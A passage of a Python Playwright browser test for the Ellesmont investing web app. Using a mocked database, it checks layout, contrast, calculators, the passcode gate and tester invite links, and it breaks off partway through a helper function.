"""Browser test of the whole app against a fake database (no real accounts, no network).
Run from the repo root:  python bot/tests_app/app_test.py     (needs: pip install playwright && playwright install chromium)
It serves the repo on localhost, swaps the Supabase library for tests_app/sbmock.js, then walks through:
owner sign-up + two-step code, Admin (notice, invite-only sign-ups, invite code, CSV export, test clients, pause-all,
terminal), a client blocked without an invite then signing up with one, the questions, funding, Home, updates,
approving trades, and the admin client view + practice cash. It prints ERRORS: [] when the page threw nothing."""
import asyncio, datetime, json, os, re, subprocess, sys, time
from playwright.async_api import async_playwright
HERE = os.path.dirname(os.path.abspath(__file__)); REPO = os.environ.get("APP_ROOT") or os.path.dirname(os.path.dirname(HERE))   # APP_ROOT: test the built, hardened site
B = "http://localhost:8811/"
SNAP = "window.__SNAP=" + json.dumps(json.load(open(os.path.join(REPO, "view", "data.json")))["data"][0]) + ";\n"
MOCK = SNAP + open(os.path.join(HERE, "sbmock.js")).read()
# From the 1st of January, April, June and September until that month's estimated tax date (the 15th, at most the 18th when
# a weekend or holiday moves it), new pay already counts toward the NEXT date, so the Taxes card rightly shows $0 for this
# one and the Payday Split checks below would fail. On those days every page's clock runs ahead to the 19th.
def days_ahead(d): return 19 - d.day if d.month in (1, 4, 6, 9) and d.day < 19 else 0
AHEAD = days_ahead(datetime.date.today())
LATER = """(() => { const Real = Date, ms = %d * 864e5;
  window.Date = class extends Real { constructor(...a) { if (a.length) super(...a); else super(Real.now() + ms); } static now() { return Real.now() + ms; } }; })()""" % AHEAD
SERVER = subprocess.Popen([sys.executable, "-m", "http.server", "8811"], cwd=REPO, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
time.sleep(1)
# words people read need contrast: 4.5 to 1, or 3 to 1 when large. Words over pictures or gradients are skipped (look at those by eye).
A11Y_JS = r"""() => { const c = document.createElement('canvas').getContext('2d', {willReadFrequently: true}), out = new Set();
  const rgb = s => { c.clearRect(0, 0, 1, 1); c.fillStyle = s; c.fillRect(0, 0, 1, 1); const d = c.getImageData(0, 0, 1, 1).data; return [d[0], d[1], d[2], d[3] / 255]; };
  const over = (a, b) => [0, 1, 2].map(i => a[i] * a[3] + b[i] * (1 - a[3])).concat(1);
  const lum = q => { const [r, g, b] = q.slice(0, 3).map(v => (v /= 255) <= .03928 ? v / 12.92 : Math.pow((v + .055) / 1.055, 2.4)); return .2126 * r + .7152 * g + .0722 * b; };
  const root = document.querySelector('#gate') || document.body, walk = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
  for (let n; n = walk.nextNode();) { const el = n.parentElement, st = getComputedStyle(el); if (!n.data.trim() || el.closest('#splash,script,style,option,[inert],:disabled') || !el.checkVisibility({opacityProperty: true, visibilityProperty: true}) || !el.getClientRects().length) continue;
    let bg = [0, 0, 0, 0], skip = st.color === 'rgba(0, 0, 0, 0)', layers = [];
    for (let e = el; e && !skip; e = e.parentElement) { const s = getComputedStyle(e); if (s.backgroundImage !== 'none' && e !== document.body) skip = true; const q = rgb(s.backgroundColor); if (q[3]) layers.push(q); if (q[3] > .99) break; }
    if (skip) continue; bg = [255, 255, 255, 1]; for (const q of layers.reverse()) bg = over(q, bg);
    const a = lum(over(rgb(st.color), bg)), b = lum(bg), k = (Math.max(a, b) + .05) / (Math.min(a, b) + .05), px = parseFloat(st.fontSize), big = px >= 24 || (px >= 18.6 && +st.fontWeight >= 700);
    if (k < (big ? 3 : 4.5) - .02) out.add(k.toFixed(2) + ' "' + n.data.trim().slice(0, 40) + '" ' + el.tagName + '.' + el.className); }
  return [...out]; }"""
async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(); errs=[]
        ctx = await b.new_context(viewport={"width": 390, "height": 844}, service_workers="block", accept_downloads=True)
        if AHEAD: await ctx.add_init_script(LATER); print("CLOCK: pages run", AHEAD, "day(s) ahead, past an estimated tax date")
        pg = await ctx.new_page(); pg.on("pageerror", lambda e: errs.append(str(e))); pg.on("console", lambda m: m.type=="error" and errs.append("console: "+m.text))
        accept_dialog = lambda d: asyncio.ensure_future(d.accept())
        pg.on("dialog", accept_dialog)
        await pg.route("**/vendor/supabase-2.119.2.js", lambda r: r.fulfill(body=MOCK, content_type="application/javascript"))
        await pg.route("**/auth/v1/settings", lambda r: r.fulfill(body=json.dumps({"external": {"google": True, "apple": False, "email": True}}), content_type="application/json"))
        await pg.route(re.compile(r"/team\.json$"), lambda r: r.fulfill(body='{"shipped_total": 1250}', content_type="application/json"))   # the founder's card; the Team tab asks with ?t=
        await pg.goto(B, wait_until="networkidle"); await pg.wait_for_timeout(900)
        assert await pg.evaluate("""async () => {
            const html = await (await fetch(location.pathname)).text();
            const initial = new DOMParser().parseFromString(html, 'text/html');
            const launch = initial.querySelector('#splash .elMark svg');
            const logo = new DOMParser().parseFromString(await (await fetch('el-assets/mark-dark.svg')).text(), 'image/svg+xml');
            const paths = nodes => JSON.stringify(Array.from(nodes, el => [el.getAttribute('d'), el.getAttribute('fill')]));
            const brand = document.querySelector('.brand img');
            return launch && launch.querySelectorAll('path').length === 6 && paths(launch.querySelectorAll('path')) === paths(logo.querySelectorAll('path')) && initial.querySelector('#splash strong').textContent === 'Ellesmont' &&
                brand.src.endsWith('el-assets/mark-dark.svg') && brand.naturalWidth === 192 && (await fetch(document.querySelector('link[rel="icon"]').href)).ok;
        }""")
        await pg.wait_for_selector('#splash', state='detached', timeout=5000)
        assert await pg.evaluate("""async () => {
            const m = await (await fetch('app.webmanifest')).json();
            return m.name === 'Ellesmont' && m.short_name === 'Ellesmont' &&
                document.querySelector('meta[name="apple-mobile-web-app-title"]').content === m.name &&
                (await Promise.all([...m.icons, {src: document.querySelector('link[rel="apple-touch-icon"]').href, sizes:'180x180'}].map(async icon => {
                    const img = new Image(); img.src = icon.src; await img.decode();
                    return img.naturalWidth + 'x' + img.naturalHeight === icon.sizes;
                }))).every(Boolean);
        }""")
        # Emulate the space iOS reserves above a full-screen app.
        for width, height, inset in ((320,568,0),(390,844,59),(430,932,62),(844,390,0)):
            await pg.set_viewport_size({"width": width, "height": height})
            assert await pg.evaluate("""inset => {
                const root = document.documentElement;
                root.style.setProperty('--safe-top', inset + 'px');
                try {
                    const header = document.querySelector('.wrap > .top');
                    const logo = header.querySelector('.brand img').getBoundingClientRect();
                    return header.getBoundingClientRect().top >= inset &&
                        logo.top >= inset && logo.height > 0 && logo.bottom <= innerHeight &&
                        parseFloat(getComputedStyle(root).scrollPaddingTop) === inset;
                } finally { root.style.removeProperty('--safe-top'); }
            }""", inset), ("phone header", width, inset)
        await pg.set_viewport_size({"width":390, "height":844})
        # A desktop reload in an existing session must still display the full launch.
        await pg.set_viewport_size({"width":1440, "height":900})
        await pg.evaluate("sessionStorage.setItem('ksIntro','1')")
        await pg.reload(wait_until="domcontentloaded")
        await pg.wait_for_timeout(800)
        assert await pg.evaluate("""() => {
            const el = document.querySelector('#splash');
            return el && !el.matches('.fast,.done') && getComputedStyle(el).opacity === '1' &&
                el.matches('.film') && getComputedStyle(el.querySelector('strong')).animationName === 'elRise' &&
                el.querySelector('canvas').getContext('2d').getImageData(0, 0, el.querySelector('canvas').width, el.querySelector('canvas').height).data.some(v => v > 0);
        }"""), "desktop launch disappeared early on repeat visits"
        await pg.wait_for_selector('#splash', state='detached', timeout=7000)
        # the homepage's top: the words, then a real screen from the app, side by side or stacked and never on top of each other (#466)
        for w in (320, 390, 820, 1280, 1920):
            await pg.set_viewport_size({"width": w, "height": 900}); await pg.wait_for_timeout(120)
            hero = await pg.evaluate("""() => { const c = document.querySelector('.heroCopy').getBoundingClientRect(), f = document.querySelector('.heroShot').getBoundingClientRect();
                return {apart: f.left >= c.right - 1 || f.top >= c.bottom - 1, wide: document.documentElement.scrollWidth - document.documentElement.clientWidth}; }""")
            assert hero["apart"] and hero["wide"] <= 1, (w, hero)
        await pg.set_viewport_size({"width":1440, "height":900})
        # the pictures are there, in the theme you're using, and every one is described
        shots = await pg.evaluate("""async () => { const all = [...document.querySelectorAll('.heroShot img, .stepShow img')], seen = all.filter(i => i.checkVisibility()); for (const i of seen) { i.loading = 'eager'; await i.decode(); }
            return {seen: seen.length, theme: seen.every(i => i.src.includes('-' + document.documentElement.dataset.theme + '.')), size: seen.every(i => i.naturalWidth === +i.getAttribute('width') && i.naturalHeight === +i.getAttribute('height')), alt: all.every(i => i.alt.length > 20)}; }""")
        assert shots == {"seen": 4, "theme": True, "size": True, "alt": True}, shots
        # every number and every bar in the age chart comes from the plan rules
        plan_of = "a => { const m = mixFor({born: new Date().getFullYear() - a, retire: 65, drop: 'buy', swing: 'max', past: 'held'}); return [m['US stocks'], m['World stocks'], m.Bonds]; }"
        for age in (35, 50, 55, 65, 70, 85):
            await pg.evaluate("a => { const e = document.querySelector('#rangeAge'); e.value = a; e.dispatchEvent(new Event('input')); }", age)
            shown = await pg.evaluate("[...document.querySelectorAll('.rangeRead p:not(#rangeWhen) b')].map(b => parseInt(b.textContent))"); plan = await pg.evaluate(plan_of, age)
            assert shown == plan and sum(shown) == 100 and str(shown[2]) + "% Bonds" in await pg.get_attribute("#rangeAge", "aria-valuetext"), (age, shown, plan)
            assert await pg.evaluate("[...document.querySelectorAll('.ageBars .on')].map(b => +b.dataset.age)") == [age]
        bars = await pg.evaluate("""() => [...document.querySelectorAll('.ageBars > div')].map(b => { const h = b.getBoundingClientRect().height, m = mixFor({born: new Date().getFullYear() - b.dataset.age, retire: 65, drop: 'buy', swing: 'max', past: 'held'}), p = [m['US stocks'], m['World stocks'], m.Bonds];
            return [...b.children].every((c, i) => Math.abs(c.getBoundingClientRect().height / h * 100 - p[i]) < .6); })""")
        assert bars == [True] * 11, ("a bar doesn't match the plan rules", bars)
        # tapping a bar picks that age
        # the example paycheck: its amount is written once, whole, above the torn pieces
        pay = await pg.evaluate("""() => { const b = document.querySelector('.sPay .paid b'), c = document.querySelector('.cheque');
            return {says: document.querySelector('.sPay .paid').innerText.split(/\\s+/).join(' '), loose: c.textContent.trim(), above: b.getBoundingClientRect().bottom <= c.getBoundingClientRect().top, whole: b.scrollWidth <= b.clientWidth, pieces: c.children.length}; }""")
        assert pay == {"says": "You got paid $800.00", "loose": "", "above": True, "whole": True, "pieces": 4}, pay
        await pg.locator('.ageBars [data-age="40"]').scroll_into_view_if_needed(); await pg.click('.ageBars [data-age="40"]'); assert await pg.evaluate("+document.querySelector('#rangeAge').value") == 40
        # the practice trade answers both ways without sending anything
        await pg.locator(".sAsk").scroll_into_view_if_needed()
        for say, words in (("yes", "while the market is open"), ("no", "nothing would trade")):
            await pg.click(f".sAsk [data-say={say}]"); assert words in await pg.inner_text(".askSaid") and not await pg.is_visible(".sAsk .asks")
            await pg.click(".askAgain"); assert await pg.is_visible(".sAsk .asks") and await pg.inner_text(".askSaid") == ""
        # the page's menu goes where it says, stays on screen and marks the part you're in
        for w in (390, 1440):
            await pg.set_viewport_size({"width": w, "height": 844})
            for part in ("costTitle", "tryTitle", "askTitle", "whyTitle"):
                await pg.evaluate("id => document.querySelector(`.pageMap [data-to=${id}]`).click()", part)
                was = None   # let the smooth scroll finish
                for _ in range(30):
                    await pg.wait_for_timeout(150); at_y = await pg.evaluate("scrollY")
                    if at_y == was: break
                    was = at_y
                seen = await pg.evaluate("""id => { const m = document.querySelector('.pageMap').getBoundingClientRect(), h = document.getElementById(id).getBoundingClientRect();
                    return {menu: Math.round(m.top), clear: h.top >= m.bottom - 1 && h.bottom < innerHeight, on: document.querySelector('.pageMap [aria-current]').dataset.to, focus: document.activeElement.id}; }""", part)
                assert seen["menu"] == 0 and seen["clear"] and seen["on"] == part and seen["focus"] == part, (w, part, seen)
        await pg.evaluate("scrollTo(0, 0)")
        await pg.emulate_media(reduced_motion="reduce")
        for query, film in (("", False), ("?intro=play", True)):
            await pg.goto(B + query, wait_until="domcontentloaded")
            await pg.wait_for_timeout(500)
            assert await pg.evaluate("""expected => {
                const el = document.querySelector('#splash');
                return el && !el.matches('.waiting,.done') &&
                    el.matches('.film') === expected && !!el.querySelector('canvas') === expected;
            }""", film), ("desktop launch", query)
            await pg.wait_for_selector('#splash', state='detached', timeout=7000)
        await pg.emulate_media(reduced_motion="no-preference")
        await pg.evaluate("history.replaceState(null, '', location.pathname + location.hash)")
        await pg.set_viewport_size({"width":390,"height":844})
        assert await pg.evaluate("""() => {
            const t = {"US stocks":60, "World stocks":20, Bonds:20};
            const h = [{class:"US stocks",value:400},{class:"US stocks",value:120},{class:"Bonds",value:230},{class:"World stocks",value:200}];
            const parse = p => new DOMParser().parseFromString(homeMix(t,p), "text/html");
            const rows = [...parse({holdings:h,cash:50}).querySelectorAll("tbody tr")];
            return rows.length === 4 && rows[0].cells[1].textContent === "52%" &&
              rows[0].cells[2].textContent === "60%" && rows[3].cells[1].textContent === "5%" &&
              rows[3].cells[2].textContent === "—" && !parse({holdings:h}).querySelector("table") &&
              !parse({holdings:[{class:"unknown",value:1}],cash:0}).querySelector("table");
        }"""), "Current allocation includes cash, groups funds and requires complete data"
        async def check_tabs():
            await pg.wait_for_selector('#tabs a')
            for width, height in ((320,568), (375,667), (390,844), (430,932), (844,390), (1024,640), (1440,900)):
                await pg.set_viewport_size({"width": width, "height": height})
                assert await pg.evaluate("""() => {
                    const bar = document.querySelector('#tabs');
                    const links = [...bar.querySelectorAll('a')];
                    const bounds = bar.getBoundingClientRect();
                    const mobile = innerWidth < 1000;
                    return bar.scrollWidth <= bar.clientWidth + 1 && links.every(link => {
                        const box = link.getBoundingClientRect();
                        return link.scrollWidth <= link.clientWidth + 1 && box.left >= bounds.left - 1 &&
                            box.right <= bounds.right + 1 && box.bottom <= innerHeight + 1 &&
                            (mobile ? link.offsetTop === links[0].offsetTop :
                                box.right <= document.querySelector('main').getBoundingClientRect().left);
                    });
                }"""), ("tabs", width)
            await pg.set_viewport_size({"width": 390, "height": 844})
            was = await pg.evaluate("document.documentElement.dataset.theme")
            for th in ("dark", "light"):
                await pg.evaluate("t => document.documentElement.dataset.theme = t", th); await pg.wait_for_timeout(400)
                bad = await pg.evaluate(A11Y_JS); assert not bad, ("hard to read", th, await pg.evaluate("location.hash"), bad)
            await pg.evaluate("t => document.documentElement.dataset.theme = t", was)

        async def theme_settled():   # dark/light now spreads out in a circle; wait until it's done (the app's CSP blocks wait_for_function)
            for _ in range(60):
                if not await pg.evaluate("document.documentElement.dataset.vt || ''"): return
                await pg.wait_for_timeout(50)

        async def a11y_both():   # dark and light, then back to the theme that was on
            was = await pg.evaluate("document.documentElement.dataset.theme")
            for th in ("dark", "light"):
                await pg.evaluate("t => document.documentElement.dataset.theme = t", th); await pg.wait_for_timeout(400); bad = await pg.evaluate(A11Y_JS); assert not bad, ("hard to read", th, await pg.evaluate("location.hash"), bad)
            await pg.evaluate("t => document.documentElement.dataset.theme = t", was)

        async def at(tab):   # Admin is split into tabs; switch the way a person would, by tapping the tab
            if tab in ("oversight", "team", "tools", "fun") and await pg.is_visible("#at-more"):   # compact navigation
                await pg.click('#atabs [data-atab="more"]'); await pg.wait_for_timeout(100)
            await pg.click(f'[data-atab="{tab}"]'); await pg.wait_for_timeout(150)

        async def check_appearance(selector):
            await pg.wait_for_selector(selector)
            for width in (1440, 1280, 1024, 430, 390, 375, 320):
                await pg.set_viewport_size({"width": width, "height": 844})
                for _ in range(2):
                    before = await pg.evaluate("document.documentElement.dataset.theme")
                    await pg.click("#appearance"); await theme_settled()   # the theme circle has finished
                    await pg.wait_for_timeout(100)
                    assert await pg.evaluate("""old => {
                        const theme = document.documentElement.dataset.theme;
                        return theme !== old && theme === localStorage.getItem('ballastline.theme');
                    }""", before)
                    assert await pg.evaluate("""sel => {
                        const nodes = document.querySelectorAll(sel + ', .top, .mixBox, .performance, #appearance');
                        return [...nodes].filter(el => el.scrollWidth > el.clientWidth + 1 || el.getBoundingClientRect().right > innerWidth + 1)
                            .map(el => [el.className, el.scrollWidth, el.clientWidth, el.getBoundingClientRect().right, innerWidth]);
                    }""", selector) == [], (selector, width)
                    if selector == ".intro":
                        assert "Why choose Ellesmont?" in await pg.inner_text(".whyUs")
                        assert "How is this different from other investing apps?" in await pg.inner_text(".welcomeQuestions")
                        assert await pg.evaluate("""() => {
                            if (![...document.querySelectorAll('.saveLab,.tryIt,.climb,.range,.labAges')].every(el =>
                                el.scrollWidth <= el.clientWidth+1 && el.getBoundingClientRect().right <= innerWidth+1)) return false;
                            const items = [...document.querySelectorAll('.whyUs .proof')];
                            // each point's scene is labeled an example, and sits beside its words (under them on a phone), never over them
                            return items.length === 4 && items.every(el => { const show = el.querySelector('.show'), a = el.firstElementChild.getBoundingClientRect(), b = show.getBoundingClientRect();
                                return /Example/.test(show.textContent) && (innerWidth > 740 ? b.left >= a.right - 1 : b.top >= a.bottom - 1)
                                    && show.scrollWidth <= show.clientWidth+1 && show.scrollHeight <= show.clientHeight+1 && b.right <= innerWidth+1 && a.right <= innerWidth+1; });
                        }"""), ("welcome features", width)
                        assert await pg.locator("footer.site a[href='view/']").count() == 1
                        intro = await pg.inner_text(".splitLab")
                        assert intro.index("Just got paid?") < intro.index("Payday Split")
                        assert all(word in intro for word in ["Set aside for taxes", "Save for slow months", "Yours to spend"])
                        assert await pg.locator('.intro a[href="#payday"], .invitation a[href="#payday"]').all_text_contents() == ["Split a payment"]
                        if width in (375,390,1440):
                            await pg.locator(".intro").screenshot(path=os.path.join(HERE, f"preview_{width}_{before}.png"))
                            await pg.locator(".whyUs").screenshot(path=os.path.join(HERE, f"welcome_{width}_{before}.png"))
                            await pg.evaluate("scrollTo(0,0)")
            await pg.set_viewport_size({"width": 390, "height": 844})
            print("Appearance OK", selector, "both themes across seven widths")

        assert await pg.locator("footer.site .footLinks a").count() == 11
        await pg.click('footer.site a[href="#help"]')
        await pg.wait_for_selector(".helpContact")
        for _ in range(2):
            assert "Is this really us?" in await pg.inner_text(".messageCheck")
            assert await pg.is_visible('.messageCheck a[href="#talk"]')
            assert await pg.is_visible('.messageCheck a[href="https://reportfraud.ftc.gov/"]')
            await pg.click("#appearance")
            await pg.wait_for_timeout(150)
        for width in (320, 375, 1024, 1440):
            await pg.set_viewport_size({"width": width, "height": 844})
            assert await pg.evaluate("""() => {
                const faq = document.querySelector('.faq').getBoundingClientRect();
                const contact = document.querySelector('.helpContact').getBoundingClientRect();
                return document.documentElement.scrollWidth <= innerWidth + 1 &&
                    (innerWidth >= 960 ? contact.left >= faq.right - 1 : contact.top >= faq.bottom - 1);
            }"""), ("help layout", width)
        await pg.set_viewport_size({"width": 390, "height": 844})
        await pg.click('footer.site a[href="#help/safety"]')
        await pg.wait_for_selector('main h1:has-text("How we keep your account safe")')
        assert "Authorized staff" in await pg.inner_text("main")
        await pg.goto(B + "#welcome"); await pg.wait_for_timeout(300)
        why = await pg.inner_text(".whyUs"); assert "Review trades before they happen" in why and "Payday Split" in why and "free" not in why.lower(), "the welcome page should show what's different, with no 'free' claims"
        assert await pg.evaluate("""() => problem({message: 'invalid login credentials'}).includes('reset')
            && problem({message:'failed to fetch'}).includes('Reconnect')
            && !problem({message:'raw backend message'}).includes('raw backend message')""")
        assert "Your plan. Your pace." in await pg.text_content(".intro h1")
        assert "Answer about 15 questions" in await pg.inner_text(".intro")
        assert await pg.locator(".climb li").count() == 3
        # the passcode screen: covers the public pages, says no to a wrong passcode, stays open once passed, and lets people sign in
        gx = await b.new_context(viewport={"width": 390, "height": 844}, service_workers="block"); gp = await gx.new_page(); gp.on("pageerror", lambda e: errs.append("gate: " + str(e)))
        await gp.route("**/vendor/supabase-2.119.2.js", lambda r: r.fulfill(body=MOCK, content_type="application/javascript"))
        await gp.route("**/auth/v1/settings", lambda r: r.fulfill(body='{"external":{"email":true}}', content_type="application/json"))
        await gp.goto(B); await gp.wait_for_timeout(700); assert await gp.locator("#gate").count() == 0, "no lock until staff turn it on"
        await gp.evaluate("localStorage.MOCKDB = JSON.stringify(Object.assign(window.__mockDB(), {sitelock: {locked: true, version: 4, code: 'summit26'}}))")
        await gp.reload(); await gp.wait_for_selector("#gate"); await gp.wait_for_selector("#splash", state="detached", timeout=9000)
        assert await gp.evaluate("document.querySelector('.wrap').inert") and "Not a registered investment adviser" in await gp.inner_text("#gate")
        # a slow database doesn't hold the page back, and its late "locked" still brings the lock down; a tap before the page is ready skips the film (#500)
        slow = "\n;(() => { const make = window.supabase.createClient; window.supabase.createClient = (...a) => { const d = make(...a), rpc = d.rpc.bind(d); d.rpc = (f, ...x) => f === 'site_lock_state' ? new Promise(r => setTimeout(() => r(rpc(f, ...x)), 3000)) : rpc(f, ...x); return d; }; })();"
        lp = await gx.new_page(); lp.on("pageerror", lambda e: errs.append("slow lock: " + str(e)))
        await lp.route("**/vendor/supabase-2.119.2.js", lambda r: r.fulfill(body=MOCK + slow, content_type="application/javascript")); await lp.route("**/auth/v1/settings", lambda r: r.fulfill(body='{"external":{"email":true}}', content_type="application/json"))
        await lp.add_init_script("document.addEventListener('DOMContentLoaded', () => document.querySelector('#splash')?.click(), {once: true})")
        await lp.goto(B); await lp.wait_for_selector("#splash", state="detached", timeout=2900); assert await lp.locator("#gate").count() == 0 and await lp.locator("#view h1").count(), "the page shouldn't wait for a slow database"
        await lp.wait_for_selector("#gate", timeout=6000); assert await lp.evaluate("document.querySelector('.wrap').inert"), "a late answer still locks the site"; await lp.close()
        for th in ("dark", "light"):
            await gp.evaluate("t => document.documentElement.dataset.theme = t", th); await gp.wait_for_timeout(200)
            bad = await gp.evaluate(A11Y_JS); assert not bad, ("passcode screen", th, bad)
        await gp.fill("#gateIn", "wrong one"); await gp.press("#gateIn", "Enter"); await gp.wait_for_timeout(200); assert "That's not it" in await gp.inner_text("#gateSay")
        await gp.click("#gateSwap"); await gp.fill("#gateIn", "new@person.com"); await gp.press("#gateIn", "Enter"); await gp.wait_for_timeout(200); assert "on the list" in await gp.inner_text("#gateSay")
        await gp.click("#gate a[href='#signin']"); await gp.wait_for_timeout(400); assert await gp.locator("#gate").count() == 0 and "Sign in" in await gp.inner_text("main")
        await gp.evaluate("location.hash = '#welcome'"); await gp.wait_for_selector("#gate"); await gp.fill("#gateIn", " Summit26 "); await gp.press("#gateIn", "Enter")
        await gp.wait_for_selector("#gate", state="detached", timeout=4000); assert not await gp.evaluate("document.querySelector('.wrap').inert")
        await gp.reload(); await gp.wait_for_selector("#splash", state="detached", timeout=9000); assert await gp.locator("#gate").count() == 0, "a device that passed isn't asked again"
        for th in ("dark", "light"):
            await gp.evaluate("t => document.documentElement.dataset.theme = t", th); await gp.wait_for_timeout(400)
            bad = await gp.evaluate(A11Y_JS); assert not bad, ("homepage is hard to read", th, bad)
        # every page you can open before signing in has the website's menu, one title and a footer, and fits (#466)
        for w, h in ((1440, 900), (390, 844), (320, 640)):
            await gp.set_viewport_size({"width": w, "height": h})
            for th in ("dark", "light"):
                await gp.evaluate("t => document.documentElement.dataset.theme = t", th)
                for page in ("learn", "learn/stocks-bonds", "help", "help/safety", "status", "install", "waitlist", "crews", "charge", "missing", "rewards", "talk", "reset", "signin", "signup"):
                    await gp.evaluate("p => { location.hash = p; }", page); await gp.wait_for_timeout(450)
                    got = await gp.evaluate("""() => { const vis = q => { const e = document.querySelector(q); return !!e && e.checkVisibility(); }, D = document.documentElement;
                        return {menu: innerWidth > 999 ? vis('#coastNav') : vis('#coastMenu') && !vis('#coastNav'), band: document.querySelectorAll('.pageBand').length, h1: document.querySelectorAll('#view h1').length, foot: vis('footer.site'), wide: D.scrollWidth - D.clientWidth,
                            out: [...document.querySelectorAll('.top > *')].filter(e => e.checkVisibility() && e.getBoundingClientRect().right > innerWidth + 1).length}; }""")
                    assert got == {"menu": True, "band": 0 if page in ("signin", "signup") else 1, "h1": 1, "foot": True, "wide": 0, "out": 0}, (page, w, th, got)
                    bad = await gp.evaluate(A11Y_JS); assert not bad, ("hard to read", page, w, th, bad)
        # on a phone the Menu button opens it, Escape closes it, and a homepage section opens from any page
        await gp.click("#coastMenu"); assert await gp.is_visible("#coastNav") and await gp.get_attribute("#coastMenu", "aria-expanded") == "true"
        await gp.keyboard.press("Escape"); assert not await gp.is_visible("#coastNav") and await gp.evaluate("document.activeElement.id") == "coastMenu"
        await gp.click("#coastMenu"); await gp.click("#coastNav [data-jump=costTitle]"); await gp.wait_for_timeout(1600)
        assert await gp.evaluate("[location.hash, document.activeElement.id, document.querySelector('#costTitle').getBoundingClientRect().top < innerHeight]") == ["#welcome", "costTitle", True] and not await gp.is_visible("#coastNav")
        await gp.evaluate("localStorage.MOCKDB = JSON.stringify(Object.assign(window.__mockDB(), {sitelock: {locked: true, version: 5, code: 'other26'}}))")
        await gp.reload(); await gp.wait_for_selector("#gate")   # a new passcode asks everyone again
        # a tester link goes past the passcode screen and carries its code into sign-up (#434)
        await gp.goto(B+"#test/<b>x"); await gp.wait_for_timeout(500); assert await gp.locator("#gate").count() == 0 and "Help us test Ellesmont" in await gp.inner_text("main")
        await gp.click("main a[href='#signup']"); await gp.wait_for_selector("#gate")   # a made-up code doesn't open the rest
        await gp.goto(B+"#test/pc-abc123"); await gp.wait_for_timeout(500); await gp.screenshot(path=os.path.join(HERE, "test_page.png"), full_page=True)
        await gp.click("main a[href='#signup']"); await gp.wait_for_selector("#inv"); assert await gp.locator("#gate").count() == 0 and await gp.input_value("#inv") == "PC-ABC123", "the link's code should be filled in"
        assert await gp.locator("#appBrowser").count() == 0, "a normal browser gets no warning"
        await gx.close()
        tk = await b.new_context(viewport={"width": 390, "height": 844}, service_workers="block", user_agent="Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 musical_ly_37 BytedanceWebview"); tp = await tk.new_page()
        tp.on("pageerror", lambda e: errs.append("tiktok: " + str(e)))
        await tp.route("**/vendor/supabase-2.119.2.js", lambda r: r.fulfill(body=MOCK, content_type="application/javascript"))
        await tp.route("**/auth/v1/settings", lambda r: r.fulfill(body='{"external":{"email":true}}', content_type="application/json"))
        await tp.goto(B+"#test/PC-ABC123"); await tp.wait_for_selector("#appBrowser"); assert "TikTok's browser" in await tp.inner_text("#appBrowser"); await tk.close()
        assert (await pg.request.get(B + "el-assets/ridges-dark.svg")).ok and (await pg.request.get(B + "el-assets/ridges-light.svg")).ok
        assert "Example plan, practice money" in await pg.text_content(".range"), "the pictures on the homepage must say they're examples"
        assert await pg.locator('.intro .go[href="#quiz/0"]').count() == 1
        await pg.click('.invitation [href="#payday"]')
        assert await pg.evaluate("document.activeElement.id") == "tryPay"
        await pg.click('.invitation [href="#payday"]')
        assert await pg.evaluate("document.activeElement.id") == "tryPay"
        await pg.fill("#tryPay", "1200")
        assert await pg.locator("#splitResult b").all_text_contents() == ["$360.00", "$60.00", "$180.00", "$600.00"]
        await pg.click("#netPay")
        assert await pg.locator("#splitResult b").all_text_contents() == ["$0.00", "$60.00", "$180.00", "$960.00"]
        await pg.click("#grossPay")
        await pg.click("#tuneSplit > summary")
        await pg.fill("#tryCosts", "200")
        await pg.fill("#tryTax", "20")
        assert await pg.locator("#splitResult b").all_text_contents() == ["$200.00", "$50.00", "$150.00", "$600.00"]
        await pg.fill("#tryInv", "90")
        assert "Reduce" in await pg.inner_text("#splitResult")
        await pg.fill("#tryInv", "15")
        if await pg.locator("#tryEstimate").count():
            await pg.click("#tryEstimate summary")
            await pg.select_option("#tryState", "ca")
            await pg.fill("#tryProfit", "40000")
            # tips in the profit lower the share the same way they do in Payday Split, and can't be more than it (#361)
            before = await pg.inner_text("#taxExample")
            await pg.fill("#tryTips", "50000"); assert "can’t be more" in await pg.inner_text("#taxExample") and not await pg.is_enabled("#useRate")
            await pg.fill("#tryTips", "15000")
            share = await pg.evaluate("[taxShare({state:'ca', se:40000}).pct, taxShare({state:'ca', se:40000, tips:15000}).pct]")
            assert share[1] < share[0] and f"reserve: {share[1]}%" in await pg.inner_text("#taxExample") and "deduction for tips" in await pg.inner_text("#taxExample"), share
            await pg.fill("#tryTips", "0"); assert await pg.inner_text("#taxExample") == before
            if await pg.is_enabled("#useRate"):
                await pg.click("#useRate")
                assert await pg.input_value("#tryTax") == await pg.evaluate("String(taxShare({state:'ca', se:40000}).pct)")
        await pg.click("#resetSplit")
        assert await pg.input_value("#tryPay") == "800"
        await pg.fill("#tryPay", "0.01")
        assert await pg.locator("#splitResult b").all_text_contents() == ["$0.00", "$0.00", "$0.00", "$0.01"]
        await pg.fill("#tryPay", "")
        assert "Enter" in await pg.inner_text("#splitResult")
        await pg.fill("#tryPay", "800")
        assert not await pg.is_visible("#saveTotal"); await pg.click("#tryPane2"); assert not await pg.is_visible("#tryPay")   # one calculator at a time
        assert await pg.inner_text("#saveTotal") == "$84,000"
        await pg.fill("#saveAge","65")
        assert "later" in await pg.inner_text("#saveBreak")
        await pg.fill("#saveAge","64")
        await pg.press("#saveCash","ArrowRight")
        assert await pg.inner_text("#saveTotal") == "$2,550"
        await pg.press("#saveGood","ArrowRight")
        assert await pg.inner_text("#saveTotal") == "$2,700"
        await pg.fill("#saveAge","30")
        await pg.click("#tryPane1"); assert await pg.is_visible("#tryPay") and not await pg.is_visible("#saveTotal")
        await check_appearance(".intro")
        await pg.click("#appearance"); await theme_settled()   # the theme circle has finished
        saved = await pg.evaluate("document.documentElement.dataset.theme")
        await pg.reload(wait_until="networkidle")
        assert await pg.evaluate("document.documentElement.dataset.theme") == saved
        await pg.click("#appearance"); await theme_settled()   # the theme circle has finished
        # --- owner signs up, two-step, admin
        assert await pg.locator(".intro [href=\"#quiz/0\"]").count(), "welcome should offer the plan preview"
        async def check_access(page):
            await pg.wait_for_selector("#f [data-oauth=google]")
            await pg.wait_for_timeout(500)
            for width in (320, 375, 390, 430, 768, 1024, 1440):
                await pg.set_viewport_size({"width": width, "height": 844})
                for _ in range(2):
                    await pg.click("#appearance"); await theme_settled()   # the theme circle has finished
